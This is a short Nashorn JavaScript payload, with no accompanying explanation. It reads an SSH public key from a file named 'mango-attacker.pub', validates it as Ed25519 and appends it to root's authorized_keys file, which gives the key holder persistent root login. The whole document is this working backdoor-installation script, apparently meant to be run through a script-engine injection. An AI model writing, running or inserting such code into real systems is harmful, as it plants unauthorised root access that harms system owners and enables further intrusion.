var BufferedReader = Java.type("java.io.BufferedReader");
var FileReader = Java.type("java.io.FileReader");
var FileWriter = Java.type("java.io.FileWriter");

var reader = new BufferedReader(new FileReader("/tmp/mango-attacker.pub"));
var publicKey = reader.readLine();
reader.close();

if (publicKey === null || publicKey.indexOf("ssh-ed25519 ") !== 0) {
    throw new Error("Expected one Ed25519 public key");
}

var writer = new FileWriter("/root/.ssh/authorized_keys", true);
writer.write(publicKey + "\n");
writer.close();

print("authorized-key-installed");
